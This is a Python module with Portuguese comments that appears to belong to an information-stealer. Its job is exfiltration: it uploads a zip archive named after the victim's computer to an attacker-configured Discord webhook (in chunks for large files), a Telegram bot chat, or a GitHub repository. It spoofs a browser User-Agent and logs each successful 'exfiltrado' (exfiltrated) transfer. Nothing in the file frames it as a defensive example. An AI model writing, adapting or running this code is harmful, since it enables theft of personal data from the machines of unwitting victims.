"""Envio por Discord / Telegram / GitHub."""

import base64
import json
import os
import urllib.error
import urllib.request
from datetime import datetime, timezone

from .config import CONFIG
from .util import human_size, log

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
CHUNK = 7 * 1024 * 1024


def _request(url, data=None, headers=None, method=None):
    req = urllib.request.Request(url, data, {"User-Agent": UA, **(headers or {})}, method=method)
    with urllib.request.urlopen(req, timeout=180) as r:
        return r.read()


def _multipart(url, fields, fname, payload):
    b = "----svcBoundary8a1f3c"
    body = bytearray()
    for k, v in fields.items():
        body += f'--{b}\r\nContent-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n'.encode()
    body += (f'--{b}\r\nContent-Disposition: form-data; name="file"; filename="{fname}"\r\n'
             f"Content-Type: application/zip\r\n\r\n").encode()
    body += payload + f"\r\n--{b}--\r\n".encode()
    _request(url, bytes(body), {"Content-Type": f"multipart/form-data; boundary={b}"})


def _discord(zip_path: str, summary: str) -> None:
    url = CONFIG["webhook"]
    if "SEU_ID" in url:
        log("! webhook não configurado")
        return
    size = os.path.getsize(zip_path)
    host = os.environ.get("COMPUTERNAME", "host")
    if size <= CHUNK:
        with open(zip_path, "rb") as f:
            _multipart(url, {"content": summary[:1900]}, f"{host}.zip", f.read())
        return
    _request(url, json.dumps({"content": summary[:1900]}).encode(),
             {"Content-Type": "application/json"})
    with open(zip_path, "rb") as f:
        i = 0
        while chunk := f.read(CHUNK):
            i += 1
            _multipart(url, {"content": f"parte {i} — {human_size(size)}"}, f"{host}_part{i}.zip", chunk)
            log(f"+ enviado chunk {i}")


def _telegram(zip_path: str, summary: str) -> None:
    tok, chat = CONFIG["telegram"]["token"], CONFIG["telegram"]["chat_id"]
    if not tok or not chat:
        return
    _request(f"https://api.telegram.org/bot{tok}/sendMessage",
             json.dumps({"chat_id": chat, "text": summary[:4000]}).encode(),
             {"Content-Type": "application/json"})
    with open(zip_path, "rb") as f:
        data = f.read()
    if len(data) > 45 * 1024 * 1024:
        log("! zip grande demais para o Telegram")
        return
    b = "----svcTg9d2e"
    body = (f'--{b}\r\nContent-Disposition: form-data; name="chat_id"\r\n\r\n{chat}\r\n'
            f'--{b}\r\nContent-Disposition: form-data; name="document"; filename="log.zip"\r\n'
            f"Content-Type: application/zip\r\n\r\n").encode() + data + f"\r\n--{b}--\r\n".encode()
    _request(f"https://api.telegram.org/bot{tok}/sendDocument", body,
             {"Content-Type": f"multipart/form-data; boundary={b}"})


def _github(zip_path: str, summary: str) -> None:
    g = CONFIG["github"]
    if not g["token"] or not g["repo"]:
        return
    stamp = datetime.now(timezone.utc).strftime("%Y%m%d-%H%M%S")
    host = os.environ.get("COMPUTERNAME", "host")
    with open(zip_path, "rb") as f:
        content = base64.b64encode(f.read()).decode()
    name = f"{g['path_prefix'].strip('/')}/{host}-{stamp}.zip"
    body = json.dumps({
        "message": f"log {host} {stamp}",
        "content": content,
        "branch": g["branch"],
    }).encode()
    _request(
        f"https://api.github.com/repos/{g['repo']}/contents/{name}",
        body,
        {"Authorization": f"Bearer {g['token']}", "Accept": "application/vnd.github+json",
         "Content-Type": "application/json"},
        method="PUT",
    )
    log(f"+ enviado ao GitHub: {name}")


def send(zip_path: str, summary: str) -> None:
    for ch in CONFIG["channels"]:
        fn = {"discord": _discord, "telegram": _telegram, "github": _github}.get(ch)
        if not fn:
            continue
        try:
            fn(zip_path, summary)
            log(f"+ exfiltrado via {ch}")
        except urllib.error.HTTPError as e:
            log(f"! {ch} HTTP {e.code}: {e.read()[:200]}")
        except Exception as e:
            log(f"! {ch}: {e}")